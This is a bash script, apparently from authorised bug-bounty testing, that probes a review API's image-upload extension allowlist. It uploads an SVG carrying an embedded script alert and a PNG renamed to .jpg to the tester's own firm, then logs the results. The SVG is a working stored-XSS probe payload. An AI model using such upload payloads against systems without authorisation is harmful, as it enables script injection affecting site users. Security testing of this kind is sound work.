#!/usr/bin/env bash
# review_ext_matrix.sh — Шаг 7.4d: границы allowlist'а расширений для image[]
#
# 7.4c: filename=x.php -> 400 "Значение «Extension» неверно." => extension берётся
# из ИМЕНИ файла клиента, но проверяется по белому списку. Вопросы:
#   G: содержимое SVG (активный контент) + filename=x.svg  -> в allowlist?
#   H: содержимое PNG + filename=x.jpg                     -> extension клиентский?
# По одному запросу, паузы, только своя фирма 96978.
# Usage: bash _tools/review_ext_matrix.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
JWT="${MR_ACC1_JWT:-}"; F=96978
OUT="_session/_tmp/review_ext_matrix.txt"; W=/tmp/mr74d; rm -rf "$W"; mkdir -p "$W"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }
[ -z "$JWT" ] && { echo no jwt >&2; exit 1; }
log "=== REVIEW EXT MATRIX $(date -Is) firm=$F ==="

cat > "$W/s.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><script>alert('MR74_SVG')</script><rect width="20" height="20" fill="#39c"/></svg>
SVG
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==' | base64 -d > "$W/p.png"
log "G: content=$(file -b "$W/s.svg")  -> filename x.svg"
log "H: content=$(file -b "$W/p.png")  -> filename x.jpg"

try() { # try <label> <file> <filename>
  local label=$1 file=$2 fn=$3
  log ""; log "### $label  file=$fn"
  local code
  code=$(curl -s -m 60 -g -H "Authorization: Bearer $JWT" -H "$H_BB" \
    -F "Review[message]=Ext matrix $label (own firm) $(date '+%F %T')" \
    -F "Review[rating]=5" \
    -F "Review[username]=ACC1 Ext $label" \
    -F "image[]=@$file;filename=$fn;type=image/png" \
    "$API/review/create?firm_id=$F" -o "$W/c_$label.json" -w '%{http_code}')
  log "create http=$code body=$(head -c 260 "$W/c_$label.json")"
  sleep 4
  curl -s -m 30 -g -H "Authorization: Bearer $JWT" -H "$H_BB" \
    "$API/review/index?page=1&per-page=2&ReviewSearch%5Bfirm_id%5D=$F&sort=-id" -o "$W/i_$label.json"
  python3 - "$W/i_$label.json" "$label" <<'PY' | tee -a "$OUT"
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
items = d if isinstance(d, list) else (d.get('data') or [])
for it in items[:2]:
    if isinstance(it, dict):
        print(f"  [{sys.argv[2]}] review {it.get('id')} images={json.dumps(it.get('images'), ensure_ascii=False)}")
PY
  sleep 2
}

try G "$W/s.svg" "x.svg"
try H "$W/p.png" "x.jpg"

log ""; log "=== END $(date -Is) ==="
